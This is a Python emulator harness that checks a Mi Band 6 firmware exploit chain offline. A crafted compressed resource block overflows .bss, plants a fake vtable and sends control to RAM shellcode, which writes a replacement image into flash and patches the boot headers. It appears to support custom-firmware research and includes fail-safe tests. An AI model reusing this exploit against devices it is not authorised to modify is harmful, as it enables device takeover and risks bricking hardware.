#!/usr/bin/env python3
"""Full offline chain: `.bss` hijack -> RAM shellcode -> slot copy -> `Pp`.

This is the live-shaped counterpart of `poc_bss.py`.  It starts from the boot
SRAM snapshot, uses the **real** NVMS handles found there and a bytearray as
the QSPI flash, and runs the real `finish` (`0x545b8`), decompressor
(`0x54d40`/`0x32540`), NVMS wrappers, CRC16 and shellcode.  Only the four
partition primitives are served by Python:

    0xe7abc  read      -> flash[start*sector + off]
    0xe7af0  erase     -> 0xff over the range
    0xe7d7e  program   -> copy the buffer into flash
    0xe7b02  pointer   -> 0x36000000 + start*sector + off

The stream is built by ``stage82.py --mode bss-ram``:

    0x0000  real resource block 0 (store, 0x1009)
    0x1009  compressed overflow block, len=0x65e10, out=0x1000
            fake handle/vtable + RAM shellcode + RES_PTR overwrite
    FW_SRC  raw Qq image, still inside block 1

After `0x545b8` reloads `*0x2007ad60`, the fake vtable sends control to the
shellcode in SRAM.  The shellcode recomputes the inactive slot from `Pp`,
copies the image down to offset 0, patches both `Pp` copies and requests a
reset.  The first two blocks rewrite resource partition sectors 0 and 1 with
the official v59 data.

Success means: the shellcode was entered, the image is at slot offset 0, both
`Pp` copies name that slot with a valid CRC, and a reset was requested.  It
does **not** prove that SRAM is executable on the real band, nor that the
400 KB of clobbered RAM (about 159 KB of `.bss`) survives interrupts during
the read.

Diagnostics:
    --fail-read / --fail-read-at N   fail the Nth slot read; proves that a
                                     partial copy leaves ``Pp`` untouched
    --fail-program N                 drop the Nth slot program write; the
                                     copy is then read back, so the guard
                                     must leave ``Pp`` untouched instead of
                                     pointing at a corrupt image
    --ram-image                      stage built by ``stage82.py --mode ram``;
                                     the shellcode must hand off to the test
                                     image with no slot/Pp writes
    --ram-corrupt                    flip a byte in that image; the CRC guard
                                     must reset without touching flash
    --ram-reset                      do not stop on the marker; a short-delay
                                     image must reach SYSRESETREQ
    --ram-real-handle                put the real resource handle back in
                                     *RES_PTR; the post-return call must write
                                     4 bytes at resource offset 6, not enter
                                     the shellcode

Usage:
    python3 poc_full_bss.py stage-bss.bin zephyr.fw [payload_patched.bin]
        [boot_sram.bin] [--active a|b] [--fail-read-at N] [--fail-program N]
    python3 poc_full_bss.py stage-ram.bin x [payload_patched.bin]
        [boot_sram.bin] --ram-image
        [--ram-corrupt | --ram-reset | --ram-real-handle]
"""

from __future__ import annotations

import argparse
import struct
import sys

from unicorn import (
    UC_HOOK_CODE,
    UC_HOOK_MEM_WRITE,
    UC_ARCH_ARM,
    UC_MODE_THUMB,
    Uc,
    UcError,
)
from unicorn.arm_const import (
    UC_ARM_REG_LR,
    UC_ARM_REG_PC,
    UC_ARM_REG_R0,
    UC_ARM_REG_R1,
    UC_ARM_REG_R2,
    UC_ARM_REG_R3,
    UC_ARM_REG_SP,
)

sys.path.insert(0, "../../tools/src")
from miband6lab.da1469x import build_product_header  # noqa: E402

FLASH_SIZE = 0x0024_0000
SRAM_BASE = 0x2000_0000
SRAM_SIZE = 0x0008_0000
FINISH = 0x0005_45B8
READ_TRAMPOLINE = 0x000E_7ABC
ERASE_TRAMPOLINE = 0x000E_7AF0
PROGRAM = 0x000E_7D7E
RES_WRITE = 0x000E_7C28
POINTER_TRAMPOLINE = 0x000E_7B02
TRAP = 0x0FF0_0000
RESET_REG = 0xE000_ED0C
LIST_HEAD = 0x2000_7A94

# D5 frees the two 0x2000-byte data buffers before queuing validation, so
# D6's 0x1400 decompressor buffer is the first fit at the freed buffer.
BUF = 0x2001_4F70
RES_PTR = 0x2007_AD60
SLOT_PTR = 0x2005_BC80
TOTAL_PTR = 0x2005_BC84
FAKE_OBJ = BUF + 0x3000
SHELL = BUF + 0x3200
RAM_IMG = 0x2006_0000
RAM_MARKER = 0x2007_CF00
RAM_SP = 0x2007_CF04
RAM_EXPECT_SP = 0x2007_C000
RAM_EXPECT_MARKER = 0x600D_C0DE
RAM_VTOR = RAM_IMG + 0x80
VTOR_REG = 0xE000_ED08

SLOT_A = 0x0000_2000             # flash offset
SLOT_B = 0x0040_0000
RES_START = 0x0139_A000
RES_BYTES = 0x008C_1000
MOCK_FLASH = RES_START + RES_BYTES
MALLOC = 0x000D_F14C
FREE = 0x000D_F258

# RTOS helpers that only block/yield or log; they do not allocate.
SKIP = {0x0DE098: 0, 0x0DDF3C: 0, 0x0DDF50: 0, 0x030BD4: 0, 0x030C5C: 0}

WINDOWS = [
    (0x1000_0000, 0x0010_0000),
    (0x3000_0000, 0x0010_0000),
    (0x3400_0000, 0x0010_0000),
    (0x3600_0000, 0x0200_0000),
    (0x3800_0000, 0x0010_0000),
    (0x4000_0000, 0x0100_0000),
    (0x5000_0000, 0x0100_0000),
    (0xE000_0000, 0x0010_0000),
]


def u32(uc, address: int) -> int:
    return struct.unpack("<I", uc.mem_read(address, 4))[0]


def handle(uc, address: int) -> tuple[int, int, int]:
    """Return (partition id, start sector, sector count) of an NVMS object."""
    raw = bytes(uc.mem_read(address, 0x14))
    return raw[0x0D], struct.unpack_from("<H", raw, 0x10)[0], \
        struct.unpack_from("<H", raw, 0x12)[0]


def find_handle(uc, partition: int) -> int:
    address = u32(uc, LIST_HEAD)
    while address:
        pid, _start, _count = handle(uc, address)
        if pid == partition:
            return address
        address = u32(uc, address)
    raise SystemExit(f"partition 0x{partition:02x} not in the NVMS list")


def main(argv: list[str]) -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("stage", nargs="?", default="/tmp/opencode/stage-bss.bin")
    ap.add_argument("fw", nargs="?",
                    default="/home/ordin/miband6-work/miband6-build/"
                            "miband6-zero/zephyr.fw")
    ap.add_argument("payload", nargs="?", default="/tmp/opencode/payload_patched.bin")
    ap.add_argument("snapshot", nargs="?", default="/tmp/opencode/boot_sram.bin")
    ap.add_argument("--active", choices=("a", "b"), default="a")
    ap.add_argument("--ram-image", action="store_true",
                    help="expect the --mode ram handoff instead of the "
                         "slot copy + Pp patch")
    ap.add_argument("--ram-corrupt", action="store_true",
                    help="flip a byte in the RAM image; the shellcode CRC "
                         "guard must reset without touching flash")
    ap.add_argument("--ram-reset", action="store_true",
                    help="do not stop on the RAM marker; run a short-delay "
                         "image to SYSRESETREQ (use --ram-delay 1)")
    ap.add_argument("--pre-alloc", type=lambda s: int(s, 0), default=0,
                    metavar="N",
                    help="allocate N bytes in the main heap before D2, to "
                         "model a live allocation that is not in the boot "
                         "snapshot; shows how a moved `buf` fails")
    ap.add_argument("--ram-any", action="store_true",
                    help="the stage is the shift-tolerant --mode ram-any "
                         "artifact: widen the shellcode hook to cover every "
                         "heap-shift landing address")
    ap.add_argument("--ram-real-handle", action="store_true",
                    help="leave the real resource handle in *RES_PTR; the "
                         "post-return call must write 4 bytes at resource "
                         "offset 6 instead of entering shellcode")
    ap.add_argument("--fail-read", action="store_true",
                    help="fail the first firmware-copy read (fail-safe test)")
    ap.add_argument("--fail-read-at", type=int, default=0, metavar="N",
                    help="fail the Nth firmware-copy read (1-based)")
    ap.add_argument("--fail-program", type=int, default=0, metavar="N",
                    help="drop the Nth slot program write and report success")
    ap.add_argument("--fail-pp", action="store_true",
                    help="drop every product-header program write; the "
                         "read-back retry loop must reset without patching Pp")
    ap.add_argument("--fail-pp-once", type=int, default=0, metavar="N",
                    help="drop the Nth product-header program write once; the "
                         "retry must still write and verify both Pp copies")
    args = ap.parse_args(argv[1:])
    if args.fail_read and not args.fail_read_at:
        args.fail_read_at = 1
    if args.ram_reset and not args.ram_image:
        ap.error("--ram-reset requires --ram-image")
    if args.ram_real_handle and not args.ram_image:
        ap.error("--ram-real-handle requires --ram-image")
    if args.ram_any and not args.ram_image:
        ap.error("--ram-any requires --ram-image")
    if args.ram_reset and args.ram_corrupt:
        ap.error("--ram-reset and --ram-corrupt are mutually exclusive")
    if args.ram_real_handle and (args.ram_reset or args.ram_corrupt):
        ap.error("--ram-real-handle cannot be combined with "
                 "--ram-reset/--ram-corrupt")

    stage = open(args.stage, "rb").read()
    if args.ram_corrupt:
        img_file_off = 0x1009 + (RAM_IMG - BUF)
        buf = bytearray(stage)
        buf[img_file_off + 0x100] ^= 0xFF   # first code byte
        stage = bytes(buf)
    fw = b"" if args.ram_image else open(args.fw, "rb").read()
    image = open(args.payload, "rb").read()
    sram = open(args.snapshot, "rb").read()
    if len(sram) != SRAM_SIZE:
        raise SystemExit(f"snapshot: expected {SRAM_SIZE} bytes, got {len(sram)}")

    if args.active == "a":
        active, inactive = SLOT_A, SLOT_B
        slot_part = 0x12                       # B is inactive
    else:
        active, inactive = SLOT_B, SLOT_A
        slot_part = 0x11                       # A is inactive

    flash = bytearray(b"\xff" * MOCK_FLASH)
    pp = build_product_header(active, flash="W25Q256JW")
    flash[0:0x1000] = pp
    flash[0x1000:0x2000] = pp
    flash[inactive:inactive + len(stage)] = stage

    uc = Uc(UC_ARCH_ARM, UC_MODE_THUMB)
    uc.mem_map(0, FLASH_SIZE)
    uc.mem_write(0, image)
    uc.mem_map(SRAM_BASE, SRAM_SIZE)
    uc.mem_write(SRAM_BASE, sram)
    for base, size in WINDOWS:
        uc.mem_map(base, size)
    uc.mem_map(TRAP, 0x1000)
    uc.mem_write(TRAP, b"\x00\xbf" * 0x800)

    slot_handle = find_handle(uc, slot_part)
    res_handle = find_handle(uc, 0x08)
    print(f"active=0x{active:x} inactive=0x{inactive:x} "
          f"slot handle=0x{slot_handle:08x} res handle=0x{res_handle:08x}")
    if args.ram_real_handle:
        # Put the real resource handle back where the stream would write the
        # fake one.  This models a read that stops before *RES_PTR: the
        # post-return 0x526c8 then takes the stock resource path.
        off = inactive + 0x1009 + (RES_PTR - BUF)
        struct.pack_into("<I", flash, off, res_handle)

    reads: list[tuple[int, int, int]] = []
    erases: list[tuple[int, int, int]] = []
    programs: list[tuple[int, int, int]] = []
    res_writes = 0
    entered = {"shell": False}
    # A shift-tolerant stage lands its shellcode at SHELL+d for d up to
    # 0x5280; the exact-address hook would miss it.
    shell_lo = SHELL
    shell_hi = SHELL + (0x5280 if args.ram_any else 0)
    reset = {"done": False}
    failed = {"done": False}
    ram = {"marker": None, "sp": None, "vtor": None}
    slot_reads = {"n": 0}
    slot_programs = {"n": 0}
    pp_programs = {"n": 0}

    def base_of(address: int) -> tuple[int, int, int]:
        pid, start, count = handle(uc, address)
        return pid, start << 12, count << 12

    def on_read(uc, _address, _size, _user):
        h = uc.reg_read(UC_ARM_REG_R0)
        off = uc.reg_read(UC_ARM_REG_R1)
        dst = uc.reg_read(UC_ARM_REG_R2)
        length = uc.reg_read(UC_ARM_REG_R3)
        if h == FAKE_OBJ:
            uc.reg_write(UC_ARM_REG_R0, -1)
        else:
            pid, base, size = base_of(h)
            if pid == slot_part and off >= 0x10000:
                slot_reads["n"] += 1
                if slot_reads["n"] == args.fail_read_at \
                        and not failed["done"]:
                    failed["done"] = True
                    uc.reg_write(UC_ARM_REG_R0, 0)
                    uc.reg_write(UC_ARM_REG_PC, uc.reg_read(UC_ARM_REG_LR))
                    return
            end = min(off + length, size)
            chunk = bytes(flash[base + off:base + end])
            uc.mem_write(dst, chunk + bytes(length - len(chunk)))
            reads.append((pid, off, dst, length))
            uc.reg_write(UC_ARM_REG_R0, length)
        uc.reg_write(UC_ARM_REG_PC, uc.reg_read(UC_ARM_REG_LR))

    def on_erase(uc, _address, _size, _user):
        h = uc.reg_read(UC_ARM_REG_R0)
        off = uc.reg_read(UC_ARM_REG_R1)
        length = uc.reg_read(UC_ARM_REG_R2)
        if h == FAKE_OBJ:
            uc.reg_write(UC_ARM_REG_R0, 0)
        else:
            pid, base, size = base_of(h)
            end = min(off + length, size)
            flash[base + off:base + end] = b"\xff" * (end - off)
            erases.append((pid, off, length))
            uc.reg_write(UC_ARM_REG_R0, 1)
        uc.reg_write(UC_ARM_REG_PC, uc.reg_read(UC_ARM_REG_LR))

    def on_program(uc, _address, _size, _user):
        nonlocal res_writes
        h = uc.reg_read(UC_ARM_REG_R0)
        off = uc.reg_read(UC_ARM_REG_R1)
        src = uc.reg_read(UC_ARM_REG_R2)
        length = uc.reg_read(UC_ARM_REG_R3)
        pid, base, size = base_of(h)
        end = min(off + length, size)
        if pid == 0x13:
            pp_programs["n"] += 1
            if args.fail_pp or pp_programs["n"] == args.fail_pp_once:
                # Simulate a silent program failure: 0x52628 reports success
                # even when 0xe7d7e did not write the data.
                programs.append((pid, off, length))
                uc.reg_write(UC_ARM_REG_R0, 1)
                uc.reg_write(UC_ARM_REG_PC, uc.reg_read(UC_ARM_REG_LR))
                return
        if pid in (0x11, 0x12):
            slot_programs["n"] += 1
            if slot_programs["n"] == args.fail_program:
                # A real program can fail silently: 0x52628 ignores the
                # return value of 0xe7d7e and still reports success.
                programs.append((pid, off, length))
                uc.reg_write(UC_ARM_REG_R0, 0)
                uc.reg_write(UC_ARM_REG_PC, uc.reg_read(UC_ARM_REG_LR))
                return
        flash[base + off:base + end] = bytes(uc.mem_read(src, end - off))
        programs.append((pid, off, length))
        if pid == 0x08:
            res_writes += 1
        uc.reg_write(UC_ARM_REG_R0, 1)
        uc.reg_write(UC_ARM_REG_PC, uc.reg_read(UC_ARM_REG_LR))

    def on_res_write(uc, _address, _size, _user):
        """Mock the resource device's vtable +0xc write (0xe7c28).

        The decompressor calls 0xe7d7e directly, but the post-return
        ``0x526c8`` goes through the real handle vtable, whose write entry is
        0xe7c28.  Without this hook the fallback executes real QSPI code.
        """
        nonlocal res_writes
        h = uc.reg_read(UC_ARM_REG_R0)
        off = uc.reg_read(UC_ARM_REG_R1)
        src = uc.reg_read(UC_ARM_REG_R2)
        length = uc.reg_read(UC_ARM_REG_R3)
        if h:
            pid, base, size = base_of(h)
            end = min(off + length, size)
            flash[base + off:base + end] = bytes(uc.mem_read(src, end - off))
            programs.append((pid, off, length))
            res_writes += 1
            uc.reg_write(UC_ARM_REG_R0, length)
        else:
            uc.reg_write(UC_ARM_REG_R0, 0)
        uc.reg_write(UC_ARM_REG_PC, uc.reg_read(UC_ARM_REG_LR))

    def on_pointer(uc, _address, _size, _user):
        h = uc.reg_read(UC_ARM_REG_R0)
        off = uc.reg_read(UC_ARM_REG_R1)
        length = uc.reg_read(UC_ARM_REG_R2)
        out = uc.reg_read(UC_ARM_REG_R3)
        if h:
            _pid, base, _size = base_of(h)
            uc.mem_write(out, struct.pack("<I", 0x3600_0000 + base + off))
            uc.reg_write(UC_ARM_REG_R0, length)
        else:
            uc.reg_write(UC_ARM_REG_R0, 0)
        uc.reg_write(UC_ARM_REG_PC, uc.reg_read(UC_ARM_REG_LR))

    def on_code(uc, address, _size, _user):
        if address in SKIP:
            uc.reg_write(UC_ARM_REG_R0, SKIP[address])
            uc.reg_write(UC_ARM_REG_PC, uc.reg_read(UC_ARM_REG_LR))
        elif shell_lo <= address <= shell_hi:
            entered["shell"] = True
        elif address == TRAP:
            uc.emu_stop()

    def on_write(uc, _access, address, size, value, _user):
        if address == RESET_REG:
            reset["done"] = True
            uc.emu_stop()
        elif address == VTOR_REG and size == 4:
            ram["vtor"] = value & 0xFFFF_FFFF
        elif address == RAM_MARKER and size == 4:
            ram["marker"] = value & 0xFFFF_FFFF
            if not args.ram_reset:
                uc.emu_stop()
        elif address == RAM_SP and size == 4:
            ram["sp"] = value & 0xFFFF_FFFF

    uc.hook_add(UC_HOOK_CODE, on_code)
    uc.hook_add(UC_HOOK_CODE, on_read, begin=READ_TRAMPOLINE,
                end=READ_TRAMPOLINE)
    uc.hook_add(UC_HOOK_CODE, on_erase, begin=ERASE_TRAMPOLINE,
                end=ERASE_TRAMPOLINE)
    uc.hook_add(UC_HOOK_CODE, on_program, begin=PROGRAM, end=PROGRAM)
    uc.hook_add(UC_HOOK_CODE, on_res_write, begin=RES_WRITE, end=RES_WRITE)
    uc.hook_add(UC_HOOK_CODE, on_pointer, begin=POINTER_TRAMPOLINE,
                end=POINTER_TRAMPOLINE)
    uc.hook_add(UC_HOOK_CODE, on_code, begin=shell_lo, end=shell_hi)
    uc.hook_add(UC_HOOK_MEM_WRITE, on_write)

    # `D2` stores these three before `D6` calls finish.  The overflow will
    # overwrite all three while the block is read back; finish reloads only
    # *0x2007ad60, which the stream sets to the fake handle.
    uc.mem_write(SLOT_PTR, struct.pack("<I", slot_handle))
    uc.mem_write(TOTAL_PTR, struct.pack("<I", len(stage)))
    uc.mem_write(RES_PTR, struct.pack("<I", res_handle))

    # Reproduce the D2/D5 allocations on the boot snapshot.  Without them the
    # next malloc lands elsewhere and the overflow would miss the globals.
    # The order and sizes are the ones measured in boot_heap.py / poc_bss.py.
    stack = [0x2001_0490]

    def call(fn: int, *args: int) -> int:
        ret = TRAP | 1
        uc.reg_write(UC_ARM_REG_SP, stack[0])
        for reg, value in zip((UC_ARM_REG_R0,), args):
            uc.reg_write(reg, value)
        uc.reg_write(UC_ARM_REG_LR, ret)
        uc.emu_start(fn | 1, ret, count=20_000_000)
        stack[0] = uc.reg_read(UC_ARM_REG_SP)
        return uc.reg_read(UC_ARM_REG_R0)

    pre = call(MALLOC, args.pre_alloc) if args.pre_alloc else 0
    session = call(MALLOC, 0x48)
    bufs = [call(MALLOC, 0x2000), call(MALLOC, 0x2000)]
    timer = call(MALLOC, 0x2C)
    # D5 frees both data buffers before it queues validation (0x53680: it
    # clears the two pointers after free).  The 0x14 validation context is
    # allocated next; the 0x1000 CRC buffer is allocated and freed by the
    # validation task.  D6 then allocates its own 0x14 context.
    call(FREE, bufs[0])
    call(FREE, bufs[1])
    d5ctx = call(MALLOC, 0x14)
    crc = call(MALLOC, 0x1000)
    call(FREE, crc)
    d6ctx = call(MALLOC, 0x14)
    print(f"D2/D5/D6: pre=0x{pre:08x} session=0x{session:08x} "
          f"buffers={[hex(x) for x in bufs]} timer=0x{timer:08x} "
          f"d5ctx=0x{d5ctx:08x} crc=0x{crc:08x} d6ctx=0x{d6ctx:08x}")

    uc.reg_write(UC_ARM_REG_SP, 0x2001_0490)
    uc.reg_write(UC_ARM_REG_LR, TRAP | 1)
    error = None
    try:
        uc.emu_start(FINISH | 1, TRAP | 1, count=200_000_000)
    except UcError as exc:  # noqa: BLE001
        error = exc
    pc = uc.reg_read(UC_ARM_REG_PC)

    want_pp = build_product_header(active, inactive, flash="W25Q256JW")
    pp0 = bytes(flash[0:0x1000])
    pp1 = bytes(flash[0x1000:0x2000])
    fw_ok = bytes(flash[inactive:inactive + len(fw)]) == fw
    res_sector0 = bytes(flash[RES_START:RES_START + 0x1000])
    res_sector1 = bytes(flash[RES_START + 0x1000:RES_START + 0x2000])
    inactive0 = bytes(flash[inactive:inactive + 0x1000])
    slot_writes = [p for p in programs if p[0] in (0x11, 0x12)]

    print(f"stage {len(stage)} bytes, fw {len(fw)} bytes")
    print(f"reads: {len(reads)}")
    for pid, off, dst, length in reads[:4]:
        print(f"  read part=0x{pid:02x} off=0x{off:x} "
              f"dst=0x{dst:08x} len=0x{length:x}")
    print(f"erases: {len(erases)}, programs: {len(programs)}, "
          f"slot writes: {len(slot_writes)}")
    print(f"resource writes: {res_writes}")
    print(f"shellcode entered: {entered['shell']}")
    print(f"stop pc=0x{pc:08x}" + (f" ({error})" if error else ""))
    print(f"*0x{RES_PTR:08x} = 0x{u32(uc, RES_PTR):08x} "
          + ("" if args.ram_any else f"(fake 0x{FAKE_OBJ:08x})"))
    print(f"reset requested: {reset['done']}")
    terminal = (u32(uc, 0x2003_3968), u32(uc, 0x2003_396C))
    print(f"heap terminal 0x20033968 = "
          f"0x{terminal[0]:08x}/0x{terminal[1]:08x} "
          f"({'ok' if terminal == (0, 0) else 'CORRUPT'})")

    if args.ram_image:
        pp_untouched = pp0 == pp and pp1 == pp
        print(f"RAM marker 0x{RAM_MARKER:08x} = "
              + (f"0x{ram['marker']:08x}" if ram["marker"] is not None
                 else "not written"))
        print(f"RAM stack 0x{RAM_SP:08x} = "
              + (f"0x{ram['sp']:08x}" if ram["sp"] is not None else "not written"))
        print(f"RAM VTOR 0x{VTOR_REG:08x} = "
              + (f"0x{ram['vtor']:08x}" if ram["vtor"] is not None
                 else "not written"))
        print(f"slot writes={slot_programs['n']} (expected 0), "
              f"Pp programs={pp_programs['n']} (expected 0), "
              f"Pp untouched={pp_untouched}, reset={reset['done']}, "
              f"res writes={res_writes}")
        if args.ram_real_handle:
            source = bytes(uc.mem_read(0x0017_1CF2, 4))
            ok = not entered["shell"] and not reset["done"] \
                and u32(uc, RES_PTR) == res_handle \
                and res_writes == 3 and slot_programs["n"] == 0 \
                and pp_programs["n"] == 0 and pp_untouched \
                and ram["vtor"] is None \
                and res_sector0[6:10] == source
            print(f"RAM real-handle fallback: *RES_PTR=0x"
                  f"{u32(uc, RES_PTR):08x} (real 0x{res_handle:08x}), "
                  f"res writes={res_writes} (expected 3), "
                  f"reset={reset['done']}, header[6:10]={source.hex()}")
            print("RAM real-handle resource-write:",
                  "PASS" if ok else "FAIL")
            return 0 if ok else 1
        if args.ram_corrupt:
            ok = entered["shell"] and ram["marker"] is None \
                and ram["vtor"] is None and reset["done"] \
                and slot_programs["n"] == 0 \
                and pp_programs["n"] == 0 and pp_untouched
            print("RAM corrupt-image guard:", "PASS" if ok else "FAIL")
            return 0 if ok else 1
        if args.ram_reset:
            ok = entered["shell"] and ram["marker"] == RAM_EXPECT_MARKER \
                and ram["sp"] == RAM_EXPECT_SP and ram["vtor"] == RAM_VTOR \
                and reset["done"] \
                and slot_programs["n"] == 0 and pp_programs["n"] == 0 \
                and pp_untouched and res_writes == 2 \
                and res_sector0 == stage[9:0x1009]
            print("RAM reset path:", "PASS" if ok else "FAIL")
            return 0 if ok else 1
        ok = entered["shell"] and ram["marker"] == RAM_EXPECT_MARKER \
            and ram["sp"] == RAM_EXPECT_SP and ram["vtor"] == RAM_VTOR \
            and slot_programs["n"] == 0 \
            and pp_programs["n"] == 0 \
            and pp_untouched and not reset["done"] and res_writes == 2 \
            and res_sector0 == stage[9:0x1009]
        print("RAM handoff:", "PASS" if ok else "FAIL")
        return 0 if ok else 1

    if args.fail_read_at:
        untouched = pp0 == pp and pp1 == pp
        expect_writes = args.fail_read_at - 1
        print(f"fail-safe at slot read {args.fail_read_at}: "
              f"Pp untouched={untouched}, "
              f"slot writes={len(slot_writes)} (expected {expect_writes}), "
              f"inactive slot still starts {inactive0[:4].hex()}")
        ok = entered["shell"] and reset["done"] and untouched \
            and u32(uc, RES_PTR) == FAKE_OBJ \
            and len(slot_writes) == expect_writes
        print("fail-safe:", "PASS" if ok else "FAIL")
        return 0 if ok else 1

    if args.fail_pp:
        pp_patched = pp0 == want_pp and pp1 == want_pp
        primary_intact = pp0 == pp
        backup_intact = pp1 == pp
        print(f"Pp write failure (all attempts): image intact={fw_ok}, "
              f"Pp patched={pp_patched}, primary intact={primary_intact}, "
              f"backup intact={backup_intact}, "
              f"Pp programs attempted={pp_programs['n']}")
        if not backup_intact:
            print("note: the failed backup write erased sector 1; the "
                  "primary copy is still valid, so the band boots the "
                  "previous image (same order as the stock writer)")
        ok = entered["shell"] and reset["done"] and fw_ok \
            and primary_intact and not pp_patched
        print("Pp retry guard:", "PASS" if ok else "FAIL")
        return 0 if ok else 1

    if args.fail_pp_once:
        pp_patched = pp0 == want_pp and pp1 == want_pp
        print(f"Pp write failure once (attempt {args.fail_pp_once}): "
              f"image intact={fw_ok}, Pp patched={pp_patched}, "
              f"Pp programs attempted={pp_programs['n']}")
        ok = entered["shell"] and reset["done"] and fw_ok and pp_patched
        print("Pp retry path:", "PASS" if ok else "FAIL")
        return 0 if ok else 1

    if args.fail_program:
        pp_patched = pp0 == want_pp and pp1 == want_pp
        pp_untouched = pp0 == pp and pp1 == pp
        print(f"program failure {args.fail_program}: image intact={fw_ok}, "
              f"Pp+6 = 0x{struct.unpack_from('<I', flash, 6)[0]:x}, "
              f"Pp patched={pp_patched}, Pp untouched={pp_untouched}")
        ok = entered["shell"] and reset["done"]
        if pp_patched and not fw_ok:
            print("DANGER: Pp points at a corrupt image; the read-back guard "
                  "is missing or broken")
            ok = False
        elif pp_untouched and not fw_ok:
            print("read-back guard blocked the Pp patch (Pp untouched)")
        else:
            ok = False
        print("program-failure guard:", "PASS" if ok else "FAIL")
        return 0 if ok else 1

    print(f"firmware at slot 0x{inactive:x}: {fw_ok}")
    print(f"Pp+6 = 0x{struct.unpack_from('<I', flash, 6)[0]:x}")
    print(f"Pp copies match: {pp0 == want_pp} {pp1 == want_pp}")
    print(f"inactive slot starts {inactive0[:4].hex()}; res sector 0 match "
          f"{res_sector0 == stage[9:0x1009]}; res sector 1 written "
          f"{res_sector1 != b'\xff' * 0x1000}")

    ok = entered["shell"] and reset["done"] and fw_ok \
        and pp0 == want_pp and pp1 == want_pp \
        and u32(uc, RES_PTR) == FAKE_OBJ \
        and res_sector0 == stage[9:0x1009] \
        and terminal == (0, 0)
    print("full chain:", "PASS" if ok else "FAIL")
    return 0 if ok else 1


if __name__ == "__main__":
    raise SystemExit(main(sys.argv))
